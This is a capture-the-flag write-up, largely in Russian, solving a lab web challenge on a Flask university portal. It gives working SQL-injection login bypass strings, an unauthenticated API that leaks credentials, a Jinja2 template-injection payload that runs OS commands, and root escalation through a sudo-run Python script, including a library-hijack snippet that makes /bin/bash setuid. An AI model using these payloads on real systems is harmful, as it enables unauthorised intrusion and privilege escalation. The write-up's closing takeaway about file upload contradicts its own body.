# AUESCity University — Port 8005

**Platform:** NatCTF | **Category:** Web | **Difficulty:** Medium | **Date:** 2026-05-12 | **Status:** ✅

---

## Target
- **Host:** 192.168.101.25:8005
- **Стек:** Python 3.12 / Flask / SQLAlchemy / SQLite / JWT

---

## Суть

> Университетский портал (Python Flask) с SQLi в логине (f-string без санитизации). Сервер не исполняет PHP — file upload есть, но шелл через него не сработает. Основной путь: SQLi bypass → IDOR `/api/v1/users` → admin creds → SSTI в `/admin/template-test` → RCE как www-data. SSH как `unistudent`, затем Python Library Hijack через sudo для root.

---

## Разведка

### Что нашли
- Flask + SQLAlchemy, порт 8005
- Login: raw SQLite query с f-string → SQLi
- Upload assignments: нет проверки расширения → .php upload
- `/api/v1/users` — no auth, возвращает хеши паролей
- JWT принимает `algorithm: none` в `/api/v1/profile`
- SSTI в `/admin/template-test` (после взлома admin)

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/login` | POST | SQLi (f-string) |
| `/student/submit` | POST | File Upload без проверки расширения |
| `/uploads/<file>` | GET | Выполнение загруженных файлов |
| `/api/v1/users` | GET | Утечка всех пользователей + хешей |
| `/api/v1/profile` | GET | JWT none alg bypass |
| `/teacher/xml-report` | POST | XXE (после логина как teacher) |
| `/admin/template-test` | POST | SSTI Jinja2 (после логина как admin) |

---

## Эксплуатация

### Шаги

**1. SQLi в логине → admin**

```bash
# username: admin'--
# password: anything
curl -X POST http://192.168.101.25:8005/login \
  -d "username=admin'--&password=x" -c cookies.txt -L
# Редиректит на /admin/dashboard — мы admin
```

**2. IDOR → admin пароль (альтернатива SQLi)**

```bash
# Без авторизации — возвращает ВСЕ юзеры с паролями
curl http://192.168.101.25:8005/api/v1/users/1
# {"username":"admin","password":"admin2025","role":"admin",...}
```

**3. SSTI → RCE как www-data**

```bash
# Логинимся как admin (SQLi или через IDOR)
curl -X POST http://192.168.101.25:8005/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin'--&password=x" -c cookies.txt -L

# SSTI в /admin/template-test
PAYLOAD='{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=="catch_warnings" %}{{ c.__init__.__globals__["__builtins__"]["__import__"]("os").popen("id").read() }}{% endif %}{% endfor %}'
curl -X POST http://192.168.101.25:8005/admin/template-test \
  -b cookies.txt \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "template=$PAYLOAD"
# → uid=33(www-data)
```

> ⚠️ Сервер — Flask/Python, PHP не исполняется. File upload работает для хранения файлов, но shell.php не выполнится. Используй SSTI.

**4. SSH как unistudent**

```bash
ssh unistudent@192.168.101.25
# Пароль: [redacted]
```

**5. Root через встроенный бэкдор в /opt/utils.py**

```bash
sudo -l
# unistudent ALL=(root) NOPASSWD: /usr/bin/python3 /opt/university_report.py

# /opt/utils.py содержит: import pty; def generate_report(): pty.spawn("/bin/bash")
# Python находит /opt/utils.py раньше чем /tmp (sys.path[0] = директория скрипта)
# Просто запускаем с интерактивным TTY:

sudo /usr/bin/python3 /opt/university_report.py
# → root shell через pty.spawn
cat /root/university_root.txt
```

> ⚠️ sudo имеет `use_pty`. Нужен интерактивный TTY: заходи через `ssh -t unistudent@<IP>`.

### Итоговый пейлоад
```bash
# SQLi bypass
username=admin'--&password=x

# SSTI RCE (www-data)
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=="catch_warnings" %}{{ c.__init__.__globals__["__builtins__"]["__import__"]("os").popen("id").read() }}{% endif %}{% endfor %}

# Root (нужен интерактивный ssh -t):
sudo /usr/bin/python3 /opt/university_report.py
# → pty.spawn root shell → cat /root/university_root.txt
```

---

## Лут

| Что | Значение |
|-----|----------|
| Admin creds | `admin / admin2025` (из API leak) |
| Student creds | `aibek_s / [redacted]` |
| unistudent SSH | `unistudent:[redacted]` |
| 🚩 Flag 1 (user) | `natctf{REDACTED}` |
| 🚩 Flag 2 (root) | `natctf{REDACTED}` |

---

## Вывод

> f-string в SQL = classic SQLi, `admin'--` убирает проверку пароля. File Upload без проверки расширения — самый простой путь к RCE. Python Library Hijack через sudo: если скрипт делает `import utils` без абсолютного пути, создай utils.py в CWD перед запуском.

---

## Пейлоады на будущее

```bash
# SQL Injection — comment bypass
admin'--
' OR '1'='1'--
' OR 1=1--

# Python Library Hijack
# Если скрипт: import utils
# И запускается через sudo без secure_path в /tmp
cat > /tmp/utils.py << 'EOF'
import os
def generate_report():
    os.system('chmod +s /bin/bash')
EOF
cd /tmp && sudo /usr/bin/python3 /opt/script.py
```

---

## References
- `/home/unistudent/personal/2025/.student_record` — Flag 1
- `/root/university_root.txt` — Flag 2
- `/opt/university_report.py` — sudo script (imports utils)
- `/var/www/html/university/uploads/` — webshell upload path
